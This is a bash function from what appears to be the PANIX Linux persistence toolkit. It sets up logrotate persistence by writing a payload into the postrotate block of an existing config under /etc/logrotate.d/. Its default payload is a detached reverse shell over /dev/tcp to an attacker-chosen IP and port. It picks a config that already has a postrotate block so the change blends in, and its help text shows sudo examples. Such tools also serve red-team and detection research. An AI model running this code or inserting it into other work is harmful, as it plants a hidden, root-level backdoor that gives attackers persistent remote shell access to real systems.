setup_logrotate() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local target_conf=""

	# Logrotate postrotate/prerotate persistence.
	#
	# Abuses logrotate's postrotate (or prerotate) script blocks to
	# execute a payload whenever logs are rotated. On modern systems,
	# logrotate runs daily via systemd (logrotate.timer) or cron.
	#
	# The payload is injected into an existing logrotate config's
	# postrotate block (e.g. /etc/logrotate.d/rsyslog). The original
	# postrotate commands are preserved — the payload is appended
	# before the existing commands.
	#
	# Root only: /etc/logrotate.d/ is owned by root.
	#
	# To force trigger: sudo logrotate -f /etc/logrotate.conf
	#
	# Ref: man logrotate (postrotate/endscript)

	usage_logrotate() {
		echo "Usage: ./panix.sh --logrotate [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --config <path>                    Target logrotate config (optional, auto-detected)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --config <path>                    Target logrotate config (optional, auto-detected)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--config )
				shift
				target_conf="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --logrotate --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (specific config):"
				echo "sudo ./panix.sh --logrotate --default --ip 10.10.10.10 --port 1337 --config /etc/logrotate.d/rsyslog"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --logrotate --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_logrotate
				exit 0
				;;
			* )
				echo "Invalid option for --logrotate: $1"
				echo "Try './panix.sh --logrotate --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "Logrotate configs in /etc/logrotate.d/ are owned by root."
		exit 1
	fi

	# Check logrotate is installed
	if ! command -v logrotate &>/dev/null; then
		echo "Error: logrotate is not installed or not in PATH."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --logrotate --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --logrotate --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --logrotate --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --logrotate --help' for more information."
		exit 1
	fi

	# ================================================================
	# Auto-detect a suitable logrotate config
	# ================================================================
	# Pick a config that already has a postrotate block — we inject
	# into it so it looks natural. Configs that rotate frequently
	# and are present on most systems are preferred.

	if [[ -z "$target_conf" ]]; then
		# Scan /etc/logrotate.d/ — prefer configs with an existing postrotate block
		if [[ -d /etc/logrotate.d ]]; then
			for conf in /etc/logrotate.d/*; do
				if [[ -f "$conf" ]] && grep -q "postrotate" "$conf" 2>/dev/null; then
					target_conf="$conf"
					break
				fi
			done
		fi

		# Fallback: pick any config in the directory
		if [[ -z "$target_conf" && -d /etc/logrotate.d ]]; then
			for conf in /etc/logrotate.d/*; do
				if [[ -f "$conf" ]]; then
					target_conf="$conf"
					break
				fi
			done
		fi

		if [[ -z "$target_conf" ]]; then
			echo "[-] Error: Could not find a suitable logrotate config in /etc/logrotate.d/."
			echo "    Specify one with --config <path>."
			exit 1
		fi

		echo "[*] Auto-detected logrotate config: $target_conf"
	else
		if [[ ! -f "$target_conf" ]]; then
			echo "[-] Warning: '$target_conf' does not exist."
			echo "    It will be created, but logrotate may not process it without"
			echo "    a matching log file path."
		fi
		echo "[*] Target logrotate config: $target_conf"
	fi

	# ================================================================
	# Inject into the logrotate config
	# ================================================================
	# Strategy:
	#   - If the config already has a postrotate block, inject the
	#     payload line right after "postrotate" (before existing cmds).
	#   - If no postrotate block exists, add one before the closing "}"
	#     of the first stanza.
	#
	# Backup the original file first.

	if [[ -f "$target_conf" ]] && ! grep -q "# PANIX" "$target_conf" 2>/dev/null; then
		cp "$target_conf" "${target_conf}.panix.bak"
		echo "[*] Backed up original config to: ${target_conf}.panix.bak"
	fi

	if grep -q "postrotate" "$target_conf" 2>/dev/null; then
		# Inject after the "postrotate" line
		sed -i "/postrotate/a\\
\\t\\t${payload} # PANIX" "$target_conf"
		echo "[+] Injected payload into existing postrotate block."
	else
		# No postrotate block — add one before the last closing "}"
		# Find the last "}" and insert a postrotate block before it
		local last_brace_line
		last_brace_line=$(grep -n "^}" "$target_conf" | tail -1 | cut -d: -f1)

		if [[ -n "$last_brace_line" ]]; then
			sed -i "${last_brace_line}i\\
\\tpostrotate\\
\\t\\t${payload} # PANIX\\
\\tendscript" "$target_conf"
			echo "[+] Added postrotate block with payload."
		else
			echo "[-] Error: Could not find a closing '}' in $target_conf."
			echo "    The config file may have an unexpected format."
			exit 1
		fi
	fi

	echo "[+] Modified logrotate config: $target_conf"

	# ================================================================
	# Validate the config
	# ================================================================

	echo "[*] Validating logrotate configuration..."
	if logrotate -d "$target_conf" &>/dev/null; then
		echo "[+] Logrotate config validation passed."
	else
		echo "[!] Warning: logrotate -d reported issues (may be non-fatal)."
		echo "[!] Check with: logrotate -d $target_conf"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Logrotate persistence established!"
	echo "[*] Config:  $target_conf"
	echo "[*] Payload fires via postrotate every time logs are rotated."
	echo "[*] Logrotate runs daily via systemd (logrotate.timer) or cron."
	echo "[*] To trigger immediately: sudo logrotate -f /etc/logrotate.conf"
}
